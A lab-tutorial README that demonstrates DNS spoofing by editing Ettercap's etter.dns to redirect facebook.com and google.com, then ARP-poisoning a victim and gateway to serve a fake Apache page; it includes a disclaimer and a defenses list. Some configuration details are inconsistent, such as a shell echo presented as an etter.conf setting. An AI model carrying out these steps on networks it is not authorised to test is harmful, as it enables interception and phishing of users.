# DNS Spoofing Practical | How DNS Spoofing Works

A hands-on lab demonstrating DNS cache poisoning / spoofing using **Ettercap** on a Kali Linux VM, performed in a private, isolated LAN for educational purposes.

> ⚠️ **Disclaimer**: This lab is for educational use only, on networks and systems you own or have explicit written permission to test. Performing DNS spoofing / ARP poisoning on networks you do not control is illegal in most jurisdictions.

---

## Table of Contents
- [What is DNS Poisoning/Spoofing?](#what-is-dns-poisoningspoofing)
- [Tools Used](#tools-used)
- [Lab Setup](#lab-setup)
- [Configuring Ettercap](#configuring-ettercap)
- [Running the Attack](#running-the-attack)
- [Defenses](#defenses-against-dns-spoofing)

---

## What is DNS Poisoning/Spoofing?

In a DNS cache poisoning attack, an attacker alters DNS records so that when a user requests a legitimate domain, their request is redirected to a different (malicious) site instead of the intended destination — usually without the user realizing it, since the fake site is often made to look like the real one.

**Attack flow:**
```
User --Request example.com--> DNS Server --(fake record injected)--> Malicious Website
                                      \--> (instead of) Legitimate Website
```

---

## Tools Used

- Kali Linux VM (attacker machine)
- Ettercap (ARP poisoning / MITM + DNS spoofing)
- Apache2 web server (hosts the fake landing page)

---

## Lab Setup

### 1. Find the attacker machine's IP address
```bash
ifconfig wlan0 | grep 'inet ' | cut -d " " -f 10
```
Alternative (lists all interfaces):
```bash
hostname -I
```

### 2. Create the landing page for the malicious website
```bash
cd /var/www/html
```
Create `index.html`:
```html
<html>
<h1>Malicious website </h1>
</html>
```

### 3. Start the malicious web server
```bash
sudo service apache2 start
# or, if already running:
service apache2 restart
```
Verify locally: visit `http://127.0.0.1/index.html` — you should see the "Malicious website" page.

### 4. Verify the website is reachable from the victim machine
Confirm the victim can reach the attacker's Apache server over the LAN before continuing.

---

## Configuring Ettercap

### Edit the DNS spoof table
```bash
nano /etc/ettercap/etter.dns
```
Add entries mapping the target domain(s) to the attacker machine's IP:
```
facebook.com          A       192.168.43.109
*.facebook.com        A       192.168.43.109
www.facebook.com      PTR     192.168.43.109

google.com            A       104.215.148.63
*.google.com          A       104.215.148.63
www.google.com        PTR     104.215.148.63
```
> Replace the IP addresses with your own attacker machine's IP for each domain you want to spoof.

### Enable IP forwarding
In `/etc/ettercap/etter.conf` (near `[privs]` / `[mitm]`), uncomment/set:
```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

---

## Running the Attack

1. Start Ettercap in GUI mode:
   ```bash
   ettercap -G
   ```
2. Select the **primary interface** (e.g. `eth0`, `wlan0`).
3. **Scan the network**: three-dot menu → **Hosts** → **Scan for Hosts**.
4. Once scanning completes: three-dot menu → **Hosts** → **Hosts List**.
5. Select the **victim machine's IP** → click **Add Target 1**.
6. Select the **gateway IP** → click **Add Target 2**.
7. Go to **MITM menu → ARP Poisoning** to start the man-in-the-middle attack.
8. With ARP poisoning active and the DNS spoof table loaded, the victim will be redirected to the attacker's malicious page when visiting the spoofed domain(s).

---

## Defenses Against DNS Spoofing

- Use **DNSSEC** to cryptographically validate DNS responses.
- Use **HTTPS** with HSTS and certificate pinning to detect fraudulent sites.
- Configure **static ARP entries** for critical hosts to prevent ARP poisoning.
- Deploy **network monitoring/IDS** tools to detect ARP/DNS anomalies.
- Use **encrypted DNS** (DNS-over-HTTPS/TLS) where possible.
- Segment networks and restrict who can run MITM tools on sensitive LANs.

---

## License / Use

This README documents a personal lab exercise and is provided for educational purposes only. No warranty; use at your own risk and only in authorized environments.
